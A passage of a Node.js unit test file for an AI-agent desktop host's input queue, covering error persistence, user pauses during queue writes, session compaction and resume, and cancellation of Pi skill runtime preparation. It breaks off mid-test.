import { createMaintenanceDrain } from '../maintenance-drain.ts';
import { idleMaintenanceSources } from '../test-support/maintenance-activity.ts';
import { registerMakerSessionSendHandler } from '../../../desktop/src/main/maker-ipc/sessionSendHandler.ts';
import { tryBeginSessionWrite } from '../../../desktop/src/main/maker-ipc/clearSessionBoundary.ts';
import { readSessionExtraDirsFromDb, readSessionWritableDirsFromDb } from '../../../desktop/src/main/maker-host/session-storage.ts';
import { bindHostProfileServices } from './profile-services.ts';
import { createHostTaskBusy } from './session-close.ts';
import { createFakeMaker } from '../test-support/input-queue-maker.mjs';
import { createTurnNotificationRegistry } from '../../../desktop/src/main/maker-ipc/turnNotificationState.ts';
import { profileReleaseFixture } from '../test-support/profile-release-fixture.mjs';
import { getDeviceLinkInvokeContext, runDeviceLinkInvokeContext, runOutsideDeviceLinkInvokeContext } from '../../../desktop/src/main/device-link/invoke-context.ts';
import { isSharedGuestTurnActive } from '../../../desktop/src/main/maker-host/sharedGuestTurnRegistry.ts';
import { assertSharedGuestMemoryAllowed, isSharedGuestMemoryConfirmedForTurn } from '../../../desktop/src/main/maker-host/sharedGuestMemoryGuard.ts';
import { test, after } from 'node:test';
import { createInterface } from 'node:readline';
import assert from 'node:assert/strict';
import { DeviceLinkError, sharedTaskGuestPeer, sharedTaskHostPeer } from '@cindy/device-link';
import { findHostIpcEntry } from '@cindy/maker-shared/host-ipc-registry';
import { CONTINUE_AFTER_APP_EXIT_PROMPT, CONTINUE_AFTER_ERROR_PROMPT, INTERRUPTED_TOOL_RESULT_GUIDANCE } from '@cindy/maker-shared/synthetic-trigger';
import { createHostIpcProxy } from '../../../desktop/src/main/host-ipc-proxy.ts';
import { createHostIpcBindings } from '../ipc-bindings/index.ts';
import { testAssemblyContext } from '../test-support/assembly-context.mjs';
import { makerTaskProjectionsIpcBindings } from '../ipc-bindings/maker-task-projections.ts';
import { createHostIpcRoute } from '../ipc-route.mjs';
import { createHostServer } from '../server.mjs';
import { requiresNativeOwnerEvent } from '../assembly/native-owner-events.ts';
import { mkdirSync, mkdtempSync, rmSync, writeFileSync, readFileSync, existsSync, readdirSync, realpathSync } from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import Database from 'better-sqlite3';
import { drizzle } from 'drizzle-orm/better-sqlite3';
import { eq, getTableColumns, getTableName } from 'drizzle-orm';
import { mediaBlobs, mediaRefs, messages, sessions } from '../../../desktop/src/main/localDb/schema.ts';
import { createBlobStore } from '../../../desktop/src/main/cindy-media/blobStore.ts';
import { createMediaIngest } from '../../../desktop/src/main/cindy-media/ingestCore.ts';
import { createMediaRefCompensationJournal } from '../../../desktop/src/main/cindy-media/refCompensationJournal.ts';
import { createImageCacheStore } from '../../../desktop/src/main/imageCacheStore.ts';
import { createHostAttachments } from '../attachments.ts';
import { setCurrentDbClient, clearCurrentDbClient } from '../../../desktop/src/main/localDb/client/current.ts';
import { saveAgentInputQueueSnapshot, loadAgentInputQueueSnapshot, loadAgentInputQueueSnapshotState, getPersistedInputClientIds } from '../../../desktop/src/main/localDb/agentInputQueueSnapshots.ts';
import { markSessionTurnStartedDurable, markSessionTurnEnded, markSessionTurnEndedDurable, drainSessionActiveTurnWrites, listInterruptedPendingRows,
  _setBootAtMsForTests } from '../../../desktop/src/main/localDb/sessionActiveTurn.ts';
import { getSessionInterruptionBootAt } from '../../../desktop/src/main/localDb/sessionInterruptionBoot.ts';
import { startupContinueQueuedItem } from '../../../desktop/src/main/maker-ipc/startupResumeRules.ts';
import { createNetworkRecoveryStore } from '../../../desktop/src/main/maker-ipc/networkRecoveryStore.ts';
import { createUsageLimitRecoveryStore } from '../../../desktop/src/main/maker-ipc/usageLimitRecoveryStore.ts';
import { createStartupResumeCore } from './startupResumeCore.ts';
import { createStartupResumeDispatcher, startupResumeQueuePorts } from './startupResumeDispatcher.ts';
import { createOwnerBoundaryStop, runOwnerBoundary } from './owner-boundary.ts';
import { logoutHostSession } from '../auth/logout.mjs';
import { serializeAuthSessionRecord } from '@cindy/auth-client';
import { AUTH_SESSION_KEY } from '../../../desktop/src/main/authCredentialKeys.ts';

import { createHostHistoryReader, readMessagesList } from './history.ts';
import { createInputQueue, holdTaskForProfile, PROFILE_HOLD_LOCK } from './input-queue.mjs';
import { forgetKnownOrcaWorkerSession, markKnownOrcaWorkerSession } from '../../../desktop/src/main/maker-ipc/orcaManualInterrupt.ts';
import { createDesktopTaskActionAuthorizer } from '../../../desktop/src/main/maker-ipc/taskActionHost.ts';
import { bindTaskActionInput, captureTaskActionDeliveryGuard, copyLocalTaskActionDeliveryBaseline, readPersistedLocalTaskActionAuth, tagLocalTaskActionDeliveryGuard, taskActionInputGuard } from '../../../desktop/src/main/maker-ipc/taskActionAuthorization.ts';
import { withToolCallAuthority } from '../../../../packages/lizi-mcps/src/tool-call-authority.ts';
import { assertSshPlainContent } from '../ssh/task-dispatch.ts';
import { collectQueuedAttachmentRefs } from '../../../desktop/src/shared/queuedAttachmentRefs.ts';
import { attachMainOwnedInputBoundary, DEVICE_INPUT_ORIGIN } from '../../../desktop/src/main/maker-ipc/mobileClientPromptNote.ts';
import { createProviderGroupSend } from './wave4/providerGroup/groupSendCore.ts';
import { USAGE_LIMIT_RESET_AUTO_RESUME_REASON } from '../../../desktop/src/shared/agentInputQueue.ts';
import { AgentInputCoordinator } from '../../../desktop/src/main/maker-ipc/agent-input-coordinator.ts';
import { createTurnExecutor } from './turn-executor.mjs';
import { createQueueReorderAdapter } from '../../../desktop/src/main/maker-ipc/sessionQueueControl.ts';
import { hostCoordinatorDeps } from './coordinator-deps.ts';
import { CredentialModeSwitchBusyError } from '../../../desktop/src/main/maker-host/credentialSwitchError.ts';
import { SILENT_STOP_DECISION_DELAY_MS } from '../../../desktop/src/main/maker-ipc/silentStopAutoResume.ts';
import { SILENT_STOP_AUTO_RESUME_SETTINGS_FILE } from '../../../desktop/src/main/maker-host/silentStopAutoResumeSettingsCore.ts';
import {
  ACP_TRANSIENT_ENTITY_NOT_FOUND_AUTO_RESUME_REASON,
  ACP_TRANSIENT_ENTITY_NOT_FOUND_MAX_CONSECUTIVE_ATTEMPTS,
  ACP_TRANSIENT_EXECUTOR_STEP_AUTO_RESUME_REASON,
  ACP_TRANSIENT_EXECUTOR_STEP_MAX_CONSECUTIVE_ATTEMPTS,
  ACP_TRANSIENT_INVALID_ARGUMENT_AUTO_RESUME_REASON,
  ACP_TRANSIENT_INVALID_ARGUMENT_MAX_CONSECUTIVE_ATTEMPTS,
  ACP_TRANSIENT_MODEL_CATALOG_AUTO_RESUME_REASON,
  ACP_TRANSIENT_MODEL_CATALOG_MAX_CONSECUTIVE_ATTEMPTS,
  INTERRUPTED_TURN_MAX_EPISODE_ATTEMPTS,
  UPSTREAM_SERVER_ERROR_MAX_CONSECUTIVE_ATTEMPTS,
} from '../../../desktop/src/main/maker-ipc/interruptedTurnAutoResume.ts';
import { lockSessionRoute } from './session-route-lock.mjs';
import { setSessionRouteLockImplementation } from '../../../desktop/src/main/localDb/sessionRouteLock.ts';
import { CONTEXT_OVERFLOW_REASON } from '../../../../packages/maker-core/src/agents/shared/context-overflow-error.ts';
import { createPiTranslateContext, translatePiEvent } from '../../../../packages/maker-core/src/agents/pi/translator.ts';
import { RECOVERY_SHUTDOWN_WAIT_MS, contextRecoveryKind, createHostContextRecovery } from './context-recovery.ts';
import { createHostCodexThreadStorage } from './codex-thread-storage.ts';
import { createHostContextRecoveryWiring } from './context-recovery-wiring.ts';
import { CODEX_HISTORY_OVERSIZED_REASON, CODEX_LIVE_TAIL_OVERSIZED_BYTES } from '@cindy/maker-core';
import { createHostContextRecoveryRollover } from './context-recovery-assembly.ts';
import { createHostAgentHandoffPending } from './handoff-pending.ts';
import { rotateOversizedBotCanonicalSessions, DEFAULT_BOT_CANONICAL_ROTATION_POLICY } from '../../../desktop/src/main/localDb/ipc/botCanonicalRotationCore.ts';
import { createBotCanonicalSessionCore } from '../../../desktop/src/main/localDb/ipc/botCanonicalSessionCore.ts';
import { setSessionOpeningModelAdmission } from '../../../desktop/src/main/localDb/sessionOpening.ts';
import {
  configureBotCanonicalReplacementCoordinator,
  createBotCanonicalReplacementCoordinator,
} from '../../../desktop/src/main/maker-ipc/botCanonicalReplacementCoordinator.ts';
import { throwIpcError } from '../../../desktop/src/main/utils/ipcValidate.ts';
import { createHostSessionHandoff } from './session-handoff.ts';
import { markCodexPlanInterrupted, writeCodexPlanUpdate } from '../../../desktop/src/main/localDb/codexPlanState.ts';
import { buildCompletedPlanGuardNote, buildPlanReconcileNote } from '../../../desktop/src/main/maker-ipc/planReconcile.ts';
import { buildGoalInactiveNote } from '../../../desktop/src/main/goal-host/inactiveNote.ts';
import { createSessionStderrOptions } from '../../../desktop/src/main/maker-ipc/sessionRequest.ts';
import { configureAppDataDir } from '../../../desktop/src/main/userDataPath.ts';
import { commitVolatileAppSession, getActiveAppSession, getActiveDataOwnerPushStamp } from '../../../desktop/src/main/appSessionState.ts';
import { configureHostOwner } from './claude-auth.mjs';
import { hostRuntimeLayout } from '../runtime-layout.mjs';
import { openOwnerDatabase } from '../../../desktop/src/main/localDb/startupCore.ts';
import { buildDialogueWorkspaceDir } from '../../../desktop/src/main/localDb/dialogueWorkspace.ts';
import { createDbClientForHandle } from '../../../desktop/src/main/localDb/client/createDbClientForHandle.ts';
import { getCurrentDbClientSnapshot } from '../../../desktop/src/main/localDb/client/current.ts';
import { OwnerSessionStorage } from '../../../desktop/src/main/localDb/sessionStorageAdapter.ts';
import { createHostRuntimeSession } from './create-runtime-session.ts';
import { createHostProviderExecutionCheck } from './send-preflight.ts';
import { bindHostSessionRuntimeHooks, createHostRuntimeSelection, hostRuntimeSelectionQueueHooks, HOST_RUNTIME_SELECTION_QUEUE_MEMBERS, HOST_RUNTIME_START_PORTS } from './runtime-selection.ts';
import { Session } from '../../../../packages/maker-core/src/session.ts';
import { acceptSessionRuntimeMutation, getSessionRuntimeControlSnapshot } from '../../../desktop/src/main/maker-ipc/sessionRuntimeControl.ts';
import { readHostSession } from '../session-reads.ts';
import { createHostSessionUpdate } from './session-update.ts';
import { createHostTaskRestore } from './task-restore.ts';
import { setSessionRestoreObserver } from '../../../desktop/src/main/localDb/sessionRestoreRetention.ts';
import { createHostRuntimePluginSettings, createHostTaskRuntimePlugins } from './task-runtime-plugins.ts';
import { createRuntimePluginHost } from '../../../desktop/src/main/cindy-brain/runtimePluginHostCore.ts';
import { writeRuntimePluginSettings } from '../../../desktop/src/main/maker-host/runtime-plugin-settings.ts';
import { installedGhostStoragePart } from '../../../desktop/src/shared/pluginIdentity.ts';
import { forgetSessionLastLiveUsage } from '../../../desktop/src/main/maker-ipc/sessionLastLiveUsage.ts';
import { withCrossProcessLock } from '../../../desktop/src/main/device-link/crossProcessLock.ts';
import { ownerScopedPath } from '../../../desktop/src/main/ownerContext.ts';
import { ownerScopedPath as dataOwnerScopedPath } from '../../../desktop/src/main/dataOwnerPath.ts';
import { libraryGrantRevocationsPath } from '../../../desktop/src/main/cindy-brain/libraryGrantRevocationCore.ts';
import { getDbClient } from '../../../desktop/src/main/localDb/client/current.ts';
import { appliedContextWindowBudgets, pendingSessionContextWindowBudgetReconciles } from '../../../desktop/src/main/maker-ipc/sessionContextWindowBudgetState.js';
import { readSessionContextWindowBudget } from '../../../desktop/src/main/maker-host/session-context-budget-store.js';
import { getUserDataDir } from '../../../desktop/src/main/userDataPath.ts';
import { getSessionProvider, setSessionProvider } from '../../../desktop/src/main/maker-host/session-provider-store.ts';
import { getSessionEffort, getSessionFastMode } from '../../../desktop/src/main/maker-host/session-effort-store.ts';
import { watchCredentialGrantRevocation } from '../../../desktop/src/main/remote-agent/executor/credentialGrants.ts';
import { withSessionPermissionChange } from '../../../desktop/src/main/maker-ipc/sessionPermissionChange.ts';
import { createUserInputEnqueue } from './user-input.ts';
import { getThinkingEnabledFromMemory } from '../../../desktop/src/main/maker-host/newMakerDefaultsCache.ts';
import { createHostMessageStore, createHostMessageRecovery } from '../message-store.ts';
import { resolveSessionReferencesWithPorts } from '../../../desktop/src/main/maker-ipc/sessionReferenceResolverCore.ts';
import { beginSessionTurnEndedSuppression, getRecoveryContextSnapshot, hasAssistantProgressAfterMessage, listErrorTailPendingRows } from '../../../desktop/src/main/localDb/sessionActiveTurn.ts';
import { acquireSendToSessionLock, isSendToSessionLockHeldByCurrentCall, sendToSessionLocks, withSendToSessionLock } from '../../../desktop/src/main/maker-ipc/sendToSessionLock.ts';
import { AgentStartupStoppedError, Maker, PiByomRouteAbsentError, TurnDispatchRejectedError, TurnDispatchUnconfirmedError, TurnPermissionPolicyUnsupportedError } from '@cindy/maker-core';
import { RemoteAgentRemoteError } from '../../../desktop/src/main/remote-agent/controller/runClient.ts';
import { createRemoteAgentHandle } from '../../../desktop/src/main/remote-agent/controller/proxyHandle.ts';
import { readSwitchOptionsAgentDeviceId } from '../../../desktop/src/main/maker-ipc/sessionAgentSwitchHandler.ts';
import { createHostSessionMovePorts } from './session-move.ts';
import { createEventHub } from '../events.mjs';
import { createHostService } from '../service.mjs';
import { estimateHandoffTokens } from '../../../desktop/src/main/maker-ipc/agentHandoff.ts';
import { createChatHandler } from '../chat.mjs';
import { EventEmitter } from 'node:events';
import { Readable } from 'node:stream';
import { redactEventForRenderer } from '../../../desktop/src/main/maker-ipc/rendererEventRedaction.ts';
import { isGatewayProxyTokenRecoveryErrorEventForProvider } from '../../../desktop/src/main/maker-ipc/gatewayProxyTokenRecovery.ts';
import { GATEWAY_PROXY_TOKEN_INVALID_REASON, UPSTREAM_SERVER_ERROR_REASON } from '@cindy/maker-shared/error-redaction';
import { applyLiveSessionSettings } from './session-settings.mjs';
import { GhostGrantConfirmBridge } from '../../../desktop/src/main/cindy-brain/ghostGrantConfirmBridge.ts';
import { AcceptedCallbackDispatchCancelled } from '../../../desktop/src/main/maker-ipc/acceptedCallbackRunner.ts';
import { MCP_APP_MESSAGE_GUARD } from '../../../desktop/src/main/mcp-apps/message.ts';
import { AUTO_REVIEW_DELEGATED_CONTINUATION, restoreInterruptedContinuationScope } from '../../../desktop/src/main/maker-ipc/autoReviewUserIntent.ts';
import { AUTO_REVIEW_USER_INTENT, AUTO_REVIEW_SOURCE_CONTENT, ASYNC_QUESTION_ANSWER, SUPERSEDE_ASYNC_QUESTIONS } from '@cindy/maker-core';
import { lifoCleanup } from '../test-support/cleanup.mjs';
import { GIT_SETTLEMENT_SEQUENCES } from '../../../desktop/src/main/maker-ipc/__tests__/gitBaselineSettlementSequences.ts';
import { pendingTurnEndSnapshot } from '../../../desktop/src/main/git-snapshot/turnEndSnapshot.ts';
import { GitSnapshotCoordinator } from '../../../desktop/src/main/git-snapshot/gitSnapshotCoordinator.ts';
import { createHash } from 'node:crypto';
import { createHostGeneratedImages } from './generated-images.ts';
import { hostBlobStore } from '../media-store.ts';
import { bindHostUiText } from '../ui-text.ts';
import { configureUiText } from '../../../desktop/src/main/uiText.ts';
import { createInteractionBroker } from './interactions.mjs';
import { consumeClaudeOpusPlanMismatch, createClaudeGatewayErrorObserver } from '../../../desktop/src/main/maker-host/claude-gateway-error-observer.ts';
import { recordClaudeRequestRoute } from '../../../desktop/src/main/maker-host/claude-session-route-registry.ts';
import { CLAUDE_GATEWAY_OPUS_PLAN_MISMATCH_REASON } from '../../../desktop/src/shared/claudeGatewayError.ts';
import { drainGeneratedImageRecovery, reconcileGeneratedImageRecovery, recoverGeneratedImagesForHistory } from '../../../desktop/src/main/cindy-media/generatedImageRecovery.ts';

function assertOwnerChangedDisposal(disposal) {
  return assert.rejects(disposal, error =>
    error instanceof AggregateError && error.errors.length > 0 && error.errors.every(cause =>
      cause instanceof Error && cause.message === 'input runtime owner changed'));
}

const unitProfile = mkdtempSync(path.join(os.tmpdir(), 'cindy-host-input-queue-'));
const signInUnitOwner = () => configureHostOwner({ userDataDir: unitProfile, ownerId: 'input-queue-unit' });
signInUnitOwner();
const unitDatabase = await (async () => {
  const sharedProfile = process.env.XDT_OFFICIAL_SHARED_PROFILE;
  delete process.env.XDT_OFFICIAL_SHARED_PROFILE;
  try {
    const layout = hostRuntimeLayout();
    configureAppDataDir(path.join(unitProfile, 'app-data'));
    const opened = await openOwnerDatabase({ userDataDir: unitProfile, ownerId: 'input-queue-unit',
      isPackaged: false, drizzleDir: layout.drizzleDir,
      sqliteVecExtPath: process.env.CINDY_HOST_SQLITE_VEC_PATH?.trim() || layout.sqliteVecPath });
    return createDbClientForHandle({ db: opened.db, drizzle: opened.drizzle, dispose: async () => opened.db.close() });
  } finally {
    if (sharedProfile !== undefined) process.env.XDT_OFFICIAL_SHARED_PROFILE = sharedProfile;
  }
})();
after(async () => {
  await unitDatabase.dispose();
  rmSync(unitProfile, { recursive: true, force: true });
});
function ensureUnitOwner() {
  if (!getActiveAppSession().dataOwnerId) signInUnitOwner();
  if (!getCurrentDbClientSnapshot()) setCurrentDbClient(unitDatabase, 'input-queue-unit');
}
ensureUnitOwner();

function createHarness(overrides = {}) {
  ensureUnitOwner();
  const maker = createFakeMaker();
  const events = [];
  const persisted = [];
  const hubListeners = new Set();
  const hub = overrides.hub ?? { publish: (event) => events.push(event) };
  const queue = createInputQueue({
    getMaker: () => maker,
    statDirectory: async () => ({ isDirectory: () => true }),
    readSession: async (sessionId) => ({
      id: sessionId,
      status: 'active',
      agentKind: 'claude-code',
      model: 'stored-model',
      workingDir: '/tmp',
      providerId: 'xd',
      permissionMode: 'ask',
      planModeEnabled: false,
    }),
    persistMessage: async (sessionId, input) => {
      persisted.push({ sessionId, ...input });
    },
    readAuthorizationHistory: async id => persisted.filter(row => row.sessionId === id),
    sent: () => {},
    admitLocalRoute: async () => {},
    ...overrides,
    hub: { publish(event) { hub.publish(event); for (const listener of [...hubListeners]) listener(event); } },
  });
  const onHubEvent = listener => { hubListeners.add(listener); return () => hubListeners.delete(listener); };
  return { maker, events, persisted, queue, onHubEvent };
}

test('Host persists action-required guidance and translations after a startup send failure', async t => {
  const persisted = [];
  const executor = createTurnExecutor({
    getMaker: () => undefined,
    isCurrent: () => true,
    isCoordinatorErrorCurrent: () => true,
    publishCoordinatorProjection() {},
    hub: { publish() {} },
    persistMessage: async (_id, row) => { persisted.push(row); return row; },
    onPersistenceError: (_id, error) => { throw new Error(error); },
  });
  t.after(() => executor.close('action-required-task'));
  const ports = hostCoordinatorDeps({
    deps: {}, executor, autoResume: {},
    coordinator: () => ({ getProjection: () => ({ recovery: null }) }),
  });
  const actionRequired = {
    action: 'open-plugin-settings',
    userMessages: { ja: '組織を連携してください。' },
  };
  const id = 'action-required-task';
  const receipt = ports.persistTerminalSendError(id, 'Link your organization.', undefined, actionRequired);
  await executor.autoResumeHistory(id).drain();
  const row = persisted.find(item => item.role === 'error');
  assert.equal(row?.clientId, receipt?.persistId);
  assert.equal(row.content.message, 'Link your organization.');
  assert.equal(row.content.reason, 'acp-action-required');
  assert.deepEqual(row.content.actionRequired, actionRequired);
});

test('a terminal stream error can be queried only after its own writer commits', { timeout: 30_000 }, async t => {
  const writing = Promise.withResolvers();
  const release = Promise.withResolvers();
  const published = Promise.withResolvers();
  const h = createHarness({ async persistMessage(_id, row) {
    if (row.role === 'error') { writing.resolve(); await release.promise; }
  } });
  t.after(() => h.queue.dispose());
  const id = 'observed-failure';
  const off = h.onHubEvent(e => { if (e.type === 'error_persisted') published.resolve(e); });
  t.after(off);
  await enqueue(h, id, { clientId: 'input', text: 'hello' });
  const runtime = h.maker.getSession(id);
  runtime.emit({ type: 'error', data: { message: 'provider failed', isTerminal: true },
    sessionTurnGeneration: runtime.generation, sessionInstanceId: runtime.instanceId });
  try {
    await writing.promise;
    const data = h.events.find(e => e.type === 'error' && e.sessionId === id)?.event.data;
    const instance = data?.errorInstanceId;
    const projectionVersion = h.queue.projection(id).hostProjectionVersion;
    assert.ok(data?.hostProjectionVersion);
    assert.equal(projectionVersion.host, data.hostProjectionVersion.host);
    assert.ok(projectionVersion.sequence > data.hostProjectionVersion.sequence);
    assert.equal(typeof instance, 'string');
    assert.equal(h.queue.readErrorBinding(id, instance), undefined);
    release.resolve();
    const committed = await published.promise;
    assert.equal(committed.errorInstanceId, instance);
    assert.equal(h.queue.readErrorBinding(id, instance), committed.persistId);
    assert.equal(h.queue.projection(id).errorInstanceId, instance);
    assert.equal(h.queue.projection(id).errorPersistId, committed.persistId);
    assert.equal(h.queue.readErrorBinding(id, 'another-error'), undefined);
  } finally { release.resolve(); }
});

test('companion resource refresh retires the old runtime on the next send', { timeout: 30_000 }, async t => {
  const h = createHarness();
  t.after(() => h.queue.dispose());
  const id = 'refresh-companion-resources';
  await enqueue(h, id, { clientId: 'first', text: 'first' });
  const before = h.maker.getSession(id);
  h.queue.refreshCompanionResources(id);
  assert.equal(h.maker.getSession(id), before);
  const delivered = Promise.withResolvers();
  t.after(h.maker.onSent(sessionId => {
    if (sessionId === id && h.maker.getSession(id)?.sent.includes('second')) delivered.resolve();
  }));
  before.emit({ type: 'done', data: {} });
  await h.queue.enqueue(id, { clientId: 'second', text: 'second' });
  await delivered.promise;
  const after = h.maker.getSession(id);
  assert.notEqual(after, before);
  assert.deepEqual(before.sent, ['first']);
  assert.deepEqual(after.sent, ['second']);
});

test('an input written while the task is paused keeps the user pause', async t => {
  const h = createHarness();
  t.after(() => h.queue.dispose());
  const id = 'paused-enqueue';
  await enqueue(h, id, { clientId: 'running', text: 'long job' });
  const coordinator = h.queue.orcaCoordinator();
  coordinator.setExecutionPaused(id, true);
  const session = h.maker.getSession(id);
  await h.queue.enqueue(id, { clientId: 'queued', text: 'stays queued' });
  assert.equal(coordinator.isExecutionPaused(id), true, 'the write guard must not lift the user pause');
  assert.ok(h.queue.projection(id).queueInteractionLocks.includes('execution-pause'),
    JSON.stringify(h.queue.projection(id)));
  session.emit({ type: 'done', data: {} });
  await settleUntil(() => !h.queue.projection(id).turnInProgress, 'the paused turn settled');
  assert.deepEqual(session.sent, ['long job'], 'the paused queue is not auto-dispatched when the turn ends');
  await h.queue.resume(id, { resumeExecution: false });
  assert.equal(coordinator.isExecutionPaused(id), true, 'a supplemental answer may only resume the queue');
  assert.deepEqual(session.sent, ['long job']);
  const delivered = new Promise((resolve, reject) => {
    // real-wait: only fires when the resumed input never reaches the engine.
    const limit = setRealTimeout(() => {
      off();
      reject(new Error(`the resumed input did not reach the engine: ${JSON.stringify(h.queue.projection(id))}`));
    }, ENQUEUE_EVENT_LIMIT_MS);
    const off = h.maker.onSent(sessionId => {
      if (sessionId !== id || session.sent.length < 2) return;
      clearRealTimeout(limit);
      off();
      resolve();
    });
  });
  delivered.catch(() => {});
  await h.queue.resume(id);
  await delivered;
  assert.deepEqual(session.sent, ['long job', 'stays queued']);
});

test('a queue write while paused keeps the user pause', async t => {
  const h = createHarness();
  t.after(() => h.queue.dispose());
  const id = 'paused-mutate';
  await enqueue(h, id, { clientId: 'running', text: 'long job' });
  await h.queue.enqueue(id, { clientId: 'queued', text: 'next job' });
  const coordinator = h.queue.orcaCoordinator();
  coordinator.setExecutionPaused(id, true);
  await h.queue.updateText(id, 'queued', 'next job, edited');
  assert.equal(coordinator.isExecutionPaused(id), true, 'editing a queued message must not resume the task');
  assert.deepEqual(h.queue.projection(id).pendingQueue.map(row => row.text), ['next job, edited']);
});

test('a control pause landing during a queue write survives the write', async t => {
  const h = createHarness();
  t.after(() => h.queue.dispose());
  const id = 'pause-during-write';
  await enqueue(h, id, { clientId: 'running', text: 'long job' });
  const coordinator = h.queue.orcaCoordinator();
  const session = h.maker.getSession(id);
  coordinator.setInputWritePause(id, true);
  await h.queue.sessionControlCommand(id, () => {
    coordinator.setExecutionPaused(id, true);
    return { ok: true };
  }, { resumeInteractions: true });
  coordinator.setInputWritePause(id, false);
  assert.equal(coordinator.isExecutionPaused(id), true,
    'the finished write must not lift the pause the user asked for');
  assert.ok(h.queue.projection(id).queueInteractionLocks.includes('execution-pause'),
    JSON.stringify(h.queue.projection(id)));
  session.emit({ type: 'done', data: {} });
  await settleUntil(() => !h.queue.projection(id).turnInProgress, 'the paused turn settled');
  assert.deepEqual(session.sent, ['long job'], 'the paused queue is not auto-dispatched when the turn ends');
  await h.queue.enqueue(id, { clientId: 'after-resume', text: 'stays queued' });
  assert.equal(coordinator.isExecutionPaused(id), true, 'a later write still keeps the owner pause');
  const delivered = new Promise((resolve, reject) => {
    // real-wait: only fires when the resumed input never reaches the engine.
    const limit = setRealTimeout(() => {
      off();
      reject(new Error(`the resumed input did not reach the engine: ${JSON.stringify(h.queue.projection(id))}`));
    }, ENQUEUE_EVENT_LIMIT_MS);
    const off = h.maker.onSent(sessionId => {
      if (sessionId !== id || session.sent.length < 2) return;
      clearRealTimeout(limit);
      off();
      resolve();
    });
  });
  delivered.catch(() => {});
  await h.queue.resume(id);
  await delivered;
  assert.deepEqual(session.sent, ['long job', 'stays queued']);
});

test('session control compaction uses native Pi capability and rejects unsupported engines', async () => {
  const h = createHarness();
  try {
    const live = await h.maker.createSession({ id: 'compact-control', agentKind: 'pi',
      model: 'stored-model', workingDir: os.tmpdir() });
    const calls = [];
    live.capabilities.manualCompact = { supported: true };
    live.compactSession = async (instructions, beforeDelivery) => {
      calls.push(instructions);
      await beforeDelivery();
      return { noop: false, tokensBefore: 120 };
    };
    const result = await h.queue.compactControl('compact-control', 'Keep the decision',
      async () => calls.push('admitted'), async () => calls.push('delivered'));
    assert.deepEqual(result, { noop: false, tokensBefore: 120 });
    assert.deepEqual(calls, ['admitted', 'admitted', 'Keep the decision', 'delivered', 'admitted']);
    live.capabilities.manualCompact = { supported: false };
    await assert.rejects(h.queue.compactControl('compact-control', undefined,
      async () => {}), { code: 'UNSUPPORTED_CAPABILITY' });
    assert.deepEqual(calls, ['admitted', 'admitted', 'Keep the decision', 'delivered', 'admitted']);
  } finally { await h.queue.dispose(); }
});

test('session control resume delivers deferred Host interactions after its queue command', async () => {
  const delivered = [];
  const h = createHarness({ interactions: { pending: () => [], resume: id => delivered.push(id), detach: () => {} } });
  try {
    const result = await h.queue.sessionControlCommand('resume-control', () => ({ ok: true }),
      { resumeInteractions: true });
    assert.deepEqual(result, { ok: true });
    assert.deepEqual(delivered, ['resume-control']);
    await h.queue.sessionControlCommand('resume-control', () => ({ ok: false }), { resumeInteractions: true });
    assert.deepEqual(delivered, ['resume-control'], 'a failed resume cannot deliver a deferred answer');
  } finally { await h.queue.dispose(); }
});

test('remote Pi skill preparation uses the stored session without sending input', async () => {
  const dir = os.tmpdir();
  const h = createHarness({ readSession: async id => ({ id, agentKind: 'pi', model: 'stored-model',
    status: 'active', workingDir: dir, sdkSessionId: 'pi-native' }) });
  try {
    await assert.rejects(h.queue.preparePiSkillRuntime('s', dir + '-other'), /unavailable|changed/);
    assert.equal(h.maker.getSession('s'), null);
    await h.queue.preparePiSkillRuntime('s', dir);
    const live = h.maker.getSession('s');
    assert.equal(live.options.resumeSessionId, 'pi-native');
    await h.queue.preparePiSkillRuntime('s', dir);
    assert.equal(h.maker.getSession('s'), live);
    assert.deepEqual(live.sent, []);
    assert.deepEqual(h.persisted, []);
  } finally { await h.queue.dispose(); }
});

test('Pi skill preparation boots the committed route after a stopped turn', async () => {
  const dir = os.tmpdir();
  let model = 'old-model';
  const h = createHarness({ readSession: async id => ({ id, agentKind: 'pi', model,
    status: 'active', workingDir: dir, providerId: 'xd', permissionMode: 'ask' }) });
  try {
    await h.queue.enqueue('s', { clientId: 'previous', text: 'previous' });
    await waitFor(() => h.maker.getSession('s')?.sent.length === 1);
    await h.queue.stop('s');
    await h.maker.closeSession('s');
    model = 'rebuilt-model';
    await h.queue.preparePiSkillRuntime('s', dir);
    assert.equal(h.maker.getSession('s').options.model, model);
    assert.deepEqual(h.maker.getSession('s').sent, []);
  } finally { await h.queue.dispose(); }
});

test('Stop invalidates Pi skill preparation before applying the selected route', async () => {
  const dir = os.tmpdir();
  let started, release;
  const verifying = new Promise(resolve => { started = resolve; });
  const commit = new Promise(resolve => { release = resolve; });
  let model = 'old-model';
  const h = createHarness({
    readSession: async id => ({ id, agentKind: 'pi', model, status: 'active', workingDir: dir }),
    applyPendingAgentSwitch: async (_id, prepare) => {
      started();
      await commit;
      prepare.assertPreparationCurrent();
      model = 'rebuilt-model';
    },
  });
  try {
    const assertPreparationCurrent = h.queue.capturePiSkillPreparation('s');
    const rejected = assert.rejects(h.queue.preparePiSkillRuntime('s', dir, { applyPendingOwnerSelection: true }),
      /input cancelled before acceptance/);
    await verifying;
    const stopping = h.queue.stop('s');
    release();
    await rejected;
    await stopping;
    await assert.rejects(h.queue.preparePiSkillRuntime('s', dir, {
      applyPendingOwnerSelection: true, assertPreparationCurrent,
    }), /input cancelled before acceptance/);
    assert.equal(model, 'old-model');
    assert.equal(h.maker.getSession('s'), null);
  } finally { await h.queue.dispose(); }
});

test('Stop prevents Pi skill preparation from booting after an in-flight lookup', async () => {
  const dir = os.tmpdir();
  let lookupStarted, release;
  const reading = new Promise(resolve => { lookupStarted = resolve; });
  const read = new Promise(resolve => { release = resolve; });
  const h = createHarness({ readSession: async id => {
    lookupStarted();
    await read;
    return { id, agentKind: 'pi', model: 'stored-model', status: 'active', workingDir: dir };
  } });
  try {
    const rejected = assert.rejects(h.queue.preparePiSkillRuntime('s', dir), /input cancelled before acceptance/);
    await reading;
    const stopping = h.queue.stop('s');
    release();
    await rejected;
    await stopping;
    assert.equal(h.maker.getSession('s'), null);
  } finally { await h.queue.dispose(); }
});

test('profile hold that starts during Pi skill preparation prevents runtime startup', async () => {
  const dir = os.tmpdir();
  let started, resume;
  const reading = new Promise(resolve => { started = resolve; });
  const pause = new Promise(resolve => { resume = resolve; });
  const h = createHarness({ readSession: async id => {
    started();
    await pause;
    return { id, agentKind: 'pi', model: 'stored-model', status: 'active', workingDir: dir };
